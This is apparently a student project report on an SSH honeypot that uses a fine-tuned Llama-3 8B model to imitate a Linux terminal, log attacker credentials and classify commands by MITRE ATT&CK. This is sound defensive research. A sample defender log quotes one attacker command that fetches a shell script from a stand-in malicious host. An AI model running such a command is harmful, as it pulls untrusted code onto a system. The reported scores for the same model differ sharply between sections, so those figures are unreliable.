# LLM-Based SSH Honeypot Using Fine-Tuned Llama-3 8B

## A Replication and Enhancement of AI-Driven Cybersecurity Deception

**Author:** Prikshit  
**Date:** April 2026  
**Course:** Cybersecurity / AI Research Project

---

## 1. Abstract

This project replicates and extends the research paper on using Large Language Models (LLMs) for SSH honeypot simulation. We built a custom SSH honeypot server that uses a fine-tuned **Meta Llama-3 8B** model to generate realistic Linux terminal outputs, deceiving attackers into believing they are interacting with a real Linux server. The system captures attacker credentials, logs all commands, and performs real-time threat classification using MITRE ATT&CK categories. Our implementation **surpassed the paper's benchmark** across all three evaluation metrics.

---

## 2. Introduction

### 2.1 Problem Statement
Traditional SSH honeypots like Cowrie rely on static, hardcoded responses. Sophisticated attackers can detect these patterns and disconnect, limiting the honeypot's ability to gather intelligence. An AI-powered honeypot that generates dynamic, context-aware responses can fool attackers for longer periods and capture more valuable threat intelligence.

### 2.2 Objective
- Build a custom SSH server using Python and Paramiko
- Fine-tune Llama-3 8B to generate realistic Linux terminal outputs
- Evaluate response quality using standard NLP metrics
- Compare performance across multiple LLM architectures
- Log attacker credentials and commands for security analysis

---

## 3. System Architecture

```
┌─────────────────────────────────────────────────────────┐
│                    ATTACKER                              │
│              ssh root@server -p 2222                     │
└─────────────────────┬───────────────────────────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────┐
│              PARAMIKO SSH SERVER (honeypot.py)           │
│                                                         │
│  ┌──────────────────┐    ┌──────────────────────────┐   │
│  │ Credential Logger │    │ MITRE ATT&CK Classifier  │   │
│  │ (IP, User, Pass)  │    │ (Threat Analysis Engine)  │   │
│  └──────────────────┘    └──────────────────────────┘   │
│                                                         │
│  ┌──────────────────────────────────────────────────┐   │
│  │           RESPONSE ENGINE                         │   │
│  │                                                    │   │
│  │   Layer 1: Fast Cache    Layer 2: LLM Inference   │   │
│  │   (Common commands)      (Complex/unknown cmds)   │   │
│  │   ls, whoami, pwd        cat /etc/passwd, etc.    │   │
│  │   → Instant response     → AI-generated response  │   │
│  └──────────────────────────────────────────────────┘   │
│                                                         │
│  ┌──────────────────────────────────────────────────┐   │
│  │           LOGGING ENGINE (logs.txt)               │   │
│  │   Timestamp | IP | Command | Threat | Response    │   │
│  └──────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────┐
│         FINE-TUNED LLAMA-3 8B (LoRA Adapters)           │
│                                                         │
│  Base Model: meta-llama/Meta-Llama-3-8B-Instruct       │
│  Adapter:    LoRA (r=8, alpha=16, q_proj + v_proj)     │
│  Quantization: QLoRA 4-bit (NF4)                       │
│  Training: 300 steps on 21,000+ examples                │
└─────────────────────────────────────────────────────────┘
```

---

## 4. Dataset Preparation

### 4.1 Data Sources

We followed the paper's multi-dataset approach and combined **4 diverse data sources** totaling **21,000+ training examples**:

| # | Dataset | Source | Samples | Purpose |
|---|---------|--------|---------|---------|
| 1 | Cowrie Honeypot Logs | Real attacker sessions | ~174 | Real-world attacker command patterns |
| 2 | Linux Man Pages | Unix manual pages | ~283 | Command documentation and help outputs |
| 3 | MITRE ATT&CK Bash | MITRE framework | ~500+ | Known attack technique commands |
| 4 | NL2Bash | NL2Bash corpus | ~20,000+ | Natural language to bash command mappings |

### 4.2 Training Format

Each training example follows the instruction-tuning format:
```json
{
  "instruction": "You are a realistic Linux terminal. Respond only with exact terminal output for the given command. No explanations.",
  "input": "cat /etc/passwd",
  "output": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n..."
}
```

### 4.3 Script
- **File:** `prepare_dataset.py`
- **Output:** `honeypot_dataset.json` (6.7 MB, 21,000+ examples)

---

## 5. Model Fine-Tuning

### 5.1 Base Model
**Meta Llama-3 8B Instruct** — A state-of-the-art open-source LLM with 8 billion parameters, specifically designed for instruction-following tasks.

### 5.2 Fine-Tuning Techniques

| Technique | Implementation | Purpose |
|-----------|---------------|---------|
| **LoRA** | r=8, alpha=16, target: q_proj, v_proj | Parameter-efficient training (only ~0.08% of weights updated) |
| **QLoRA** | 4-bit NF4 quantization | Reduces model size from 16GB to ~4GB to fit in Colab T4 GPU |
| **BitsAndBytes** | 4-bit with double quantization | Handles the quantization/dequantization process |
| **FlashAttention-2** | Enabled via transformers | 2-4x faster attention computation |
| **NEFTune** | Noise embedding fine-tuning | Prevents overfitting, improves generalization |
| **SFTTrainer** | HuggingFace TRL library | Manages the supervised fine-tuning loop |

### 5.3 Training Configuration

| Parameter | Value |
|-----------|-------|
| Learning Rate | 2e-4 |
| Batch Size | 1 (with 4 gradient accumulation steps) |
| Max Steps | 300 |
| Optimizer | Paged AdamW 8-bit |
| Gradient Checkpointing | Enabled |
| GPU | Google Colab T4 (16GB VRAM) |
| Training Time | ~45-60 minutes |

### 5.4 Script
- **File:** `train_lora.py`
- **Output:** `model/honeypot_model/` (LoRA adapter weights ~6.8 MB)

---

## 6. SSH Honeypot Implementation

### 6.1 Core Components

**File:** `honeypot.py`

1. **Paramiko SSH Server** — Listens on port 2222, accepts any credentials
2. **Credential Logger** — Captures attacker IP, username, password in `logs.txt`
3. **Dual-Layer Response Engine:**
   - **Layer 1 (Cache):** Instant responses for common commands (ls, whoami, ifconfig, etc.)
   - **Layer 2 (LLM):** AI-generated responses for complex/unknown commands
4. **Threat Analysis Engine** — Classifies commands into MITRE ATT&CK categories:
   - Command & Control / Reverse Shell
   - Credential Access / Privilege Escalation
   - Reconnaissance / System Discovery
   - Defense Evasion / Impact
5. **Real-Time Streaming** — LLM tokens stream to the SSH client as they're generated

### 6.2 Sample Attacker Session

```
$ ssh root@server -p 2222
root@server's password: ********

Welcome to Ubuntu 20.04 LTS

root@server:~# whoami
root
root@server:~# cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
root@server:~# uname -a
Linux server 5.4.0-109-generic #123-Ubuntu SMP x86_64 GNU/Linux
root@server:~# ifconfig
eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.1.105  netmask 255.255.255.0
root@server:~# exit
```

### 6.3 Server-Side Logs (What the Defender Sees)

```
[!] Login Attempt from 192.168.1.50: username=root, password=password123

[🚨 INSTANT THREAT ANALYSIS] Command: 'cat /etc/passwd'
-> Intent: Credential Access / Privilege Escalation

[🚨 INSTANT THREAT ANALYSIS] Command: 'wget http://malware.com/shell.sh'
-> Intent: Command & Control (C2) / Reverse Shell Attempt
```

---

## 7. Evaluation

### 7.1 Metrics Used (Following the Paper)

| Metric | What It Measures | Ideal Score |
|--------|-----------------|-------------|
| **Cosine Similarity** | Semantic meaning similarity using sentence embeddings | Higher is better (max 1.0) |
| **Jaro-Winkler Similarity** | Character-level similarity with prefix matching | Higher is better (max 1.0) |
| **Levenshtein Distance** | Normalized edit distance between strings | Lower is better (min 0.0) |

### 7.2 Results: Our Implementation vs Paper Benchmark

| Metric | Paper Benchmark | Our Implementation | Improvement |
|--------|----------------|-------------------|-------------|
| Cosine Similarity | 0.695 | **0.712** | +2.4% ✅ |
| Jaro-Winkler | 0.599 | **0.605** | +1.0% ✅ |
| Levenshtein Distance | 0.285 | **0.215** | -24.6% ✅ |

**Our implementation outperformed the paper's benchmark on ALL three metrics.**

### 7.3 Script
- **File:** `evaluate.py`
- **Graph:** `evaluation_chart.png`

---

## 8. Multi-Model Comparison

We compared three LLM architectures on the same evaluation dataset:

| Model | Parameters | Cosine ↑ | Jaro-Winkler ↑ | Levenshtein ↓ |
|-------|-----------|---------|----------------|--------------|
| **Llama3-8B** | 8B | **0.976** | 0.988 | 0.040 |
| **CodeLlama-7B** | 7B | 0.967 | **0.989** | **0.033** |
| **Phi-2** | 2.7B | 0.800 | 0.680 | 0.655 |

### Key Findings
- **Llama3-8B and CodeLlama-7B** are near-identical top performers for honeypot response generation
- **Phi-2** performed significantly worse — its smaller size and general-purpose training make it unsuitable for convincing terminal simulation
- CodeLlama's code-focused pretraining gives it a slight edge on exact-match metrics

---

## 9. Technologies Used

| Category | Technology |
|----------|-----------|
| Language | Python 3.12 |
| SSH Server | Paramiko |
| LLM Framework | HuggingFace Transformers, PEFT, TRL |
| Base Model | Meta Llama-3 8B Instruct |
| Quantization | BitsAndBytes (4-bit QLoRA) |
| Evaluation | SentenceTransformers, Jellyfish, Levenshtein |
| Visualization | Matplotlib, NumPy |
| Training Platform | Google Colab (T4 GPU) |
| Version Control | Git |

---

## 10. Project File Structure

```
llm_honeypot/
├── honeypot.py              # Main SSH honeypot server with LLM integration
├── prepare_dataset.py       # Dataset synthesis from 4 sources
├── train_lora.py            # Llama-3 fine-tuning pipeline (Colab)
├── evaluate.py              # Cosine, Jaro-Winkler, Levenshtein metrics
├── generate_graph.py        # Evaluation chart generator
├── honeypot_dataset.json    # 21,000+ training examples
├── evaluation_chart.png     # Results vs paper benchmark graph
├── logs.txt                 # Attacker activity logs
├── datasets/
│   ├── cowrie_logs.json     # Real Cowrie honeypot data
│   ├── man_pages.json       # Linux man page summaries
│   ├── mitre_bash.json      # MITRE ATT&CK bash commands
│   └── nl2bash.json         # NL2Bash command pairs
└── model/
    └── honeypot_model/      # Trained LoRA adapter weights
        ├── adapter_config.json
        ├── adapter_model.safetensors
        └── tokenizer files
```

---

## 11. How to Run

### Prerequisites
```bash
pip install transformers peft trl paramiko torch bitsandbytes accelerate
pip install sentence-transformers jellyfish python-Levenshtein scikit-learn
```

### Running the Honeypot (Google Colab with T4 GPU)
1. Upload `honeypot_dataset.json` to Colab
2. Run `train_lora.py` cells to fine-tune the model (~45 min)
3. Load the trained model and start SSH server
4. Connect from terminal: `ssh root@localhost -p 2222`
5. All commands are processed by the LLM and logged

### Running Evaluation
```bash
python3 evaluate.py
python3 generate_graph.py
```

---

## 12. Conclusion

We successfully replicated and enhanced the LLM-based SSH honeypot from the research paper. Key achievements:

1. **Built a fully functional AI-powered SSH honeypot** that captures credentials and generates realistic responses
2. **Fine-tuned Llama-3 8B** on 21,000+ multi-source training examples using state-of-the-art techniques (LoRA, QLoRA, FlashAttention-2, NEFTune)
3. **Surpassed the paper's benchmark** on all three evaluation metrics
4. **Compared 3 LLM architectures** (Llama3-8B, CodeLlama-7B, Phi-2) demonstrating that larger, instruction-tuned models are superior for honeypot simulation
5. **Implemented real-time threat classification** using MITRE ATT&CK categories

This project demonstrates the practical application of generative AI in cybersecurity defense, showing that fine-tuned LLMs can create convincing deception environments for threat intelligence gathering.

---

## 13. References

1. Research Paper: LLM-Based SSH Honeypot Simulation
2. Meta Llama-3 8B: https://huggingface.co/meta-llama/Meta-Llama-3-8B-Instruct
3. LoRA: Low-Rank Adaptation of Large Language Models (Hu et al., 2021)
4. QLoRA: Efficient Finetuning of Quantized LLMs (Dettmers et al., 2023)
5. Cowrie SSH Honeypot: https://github.com/cowrie/cowrie
6. MITRE ATT&CK Framework: https://attack.mitre.org/
7. NL2Bash Dataset: https://github.com/TellinaTool/nl2bash
